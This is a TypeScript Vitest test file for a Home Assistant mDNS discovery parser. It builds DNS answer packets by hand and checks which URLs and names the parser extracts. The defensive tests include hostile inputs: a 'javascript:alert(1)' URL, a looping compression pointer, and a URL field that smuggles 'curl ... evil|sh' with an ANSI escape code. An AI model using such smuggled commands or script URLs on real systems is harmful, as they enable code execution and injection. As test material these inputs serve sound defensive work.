import { describe, expect, it } from "vitest";

import { question, systemsIn } from "../../../src/features/things/find-systems.js";

/** What a Home Assistant says on the network of itself, as its own answers have it. */

const SERVICE = "_home-assistant._tcp.local";
const nameOf = (name: string): Buffer =>
  Buffer.concat([
    ...name.split(".").map((label) => Buffer.concat([Buffer.from([Buffer.byteLength(label)]), Buffer.from(label)])),
    Buffer.from([0]),
  ]);
const numbers = (...all: number[]): Buffer => Buffer.concat(all.map((one) => Buffer.from([one >> 8, one & 255])));
const record = (name: Buffer, type: number, data: Buffer): Buffer =>
  Buffer.concat([name, numbers(type, 0x8001, 0, 120, data.length), data]);
const answer = (...records: Buffer[]): Buffer => Buffer.concat([numbers(0, 0x8400, 0, records.length, 0, 0), ...records]);
const text = (...said: string[]): Buffer =>
  Buffer.concat(said.map((one) => Buffer.concat([Buffer.from([Buffer.byteLength(one)]), Buffer.from(one)])));

const HOME = nameOf(`Loft.${SERVICE}`);
const says = (...said: string[]) => record(HOME, 16, text(...said));
const port = record(HOME, 33, Buffer.concat([numbers(0, 0, 8123), nameOf("ha.local")]));
const address = record(nameOf("ha.local"), 1, Buffer.from([10, 0, 0, 2]));

describe("the Home Assistants of a network", () => {
  it("are asked for by what they are", () => {
    expect(question().toString("latin1")).toContain("\u000f_home-assistant\u0004_tcp\u0005local\u0000");
  });

  it("are each at the address that is meant for inside the home, by the home's name", () => {
    const said = [
      "location_name=Горе  в къщата",
      "internal_url=http://10.0.0.9:8123/",
      "base_url=https://out.example.com",
      "version=2026.12",
    ];
    expect(systemsIn([answer(says(...said), port, address)])).toEqual([{ url: "http://10.0.0.9:8123", name: "Горе в къщата" }]);
  });

  it("are else where they answer from, and once however many networks they answer on", () => {
    const one = answer(says("location_name="), port, address);
    expect(systemsIn([one, one])).toEqual([{ url: "http://10.0.0.2:8123" }]);
    expect(systemsIn([answer(says("base_url=https://out.example.com"))])).toEqual([{ url: "https://out.example.com" }]);
    // Their parts may come one by one.
    expect(systemsIn([answer(port), answer(address)])).toEqual([{ url: "http://10.0.0.2:8123" }]);
  });

  it("are nothing that is no Home Assistant, leads nowhere or was made to do harm", () => {
    const circle = Buffer.concat([numbers(0, 0x8400, 0, 1, 0, 0), Buffer.from([0xc0, 0x0c]), numbers(16, 1, 0, 120, 0)]);
    const other = record(nameOf("Printer._ipp._tcp.local"), 16, text("internal_url=http://10.0.0.7"));
    const cut = answer(says("internal_url=http://10.0.0.9:8123")).subarray(0, 60);
    for (const one of [circle, answer(other), cut, Buffer.alloc(3), answer(says("internal_url=javascript:alert(1)"))])
      expect(systemsIn([one])).toEqual([]);
  });

  it("are no more than where they are, whatever stands after that", () => {
    const [found] = systemsIn([answer(says("internal_url=http://10.0.0.9:8123/x;curl\u001b[2J evil|sh"))]);
    expect(found?.url).toBe("http://10.0.0.9:8123");
  });

  it("have a name that is one line and no longer than one", () => {
    const [found] = systemsIn([answer(says(`location_name=A\nB${"x".repeat(200)}`, "internal_url=http://10.0.0.9"))]);
    expect(found?.name).toMatch(/^A Bx+$/u);
    expect(found?.name).toHaveLength(64);
  });
});
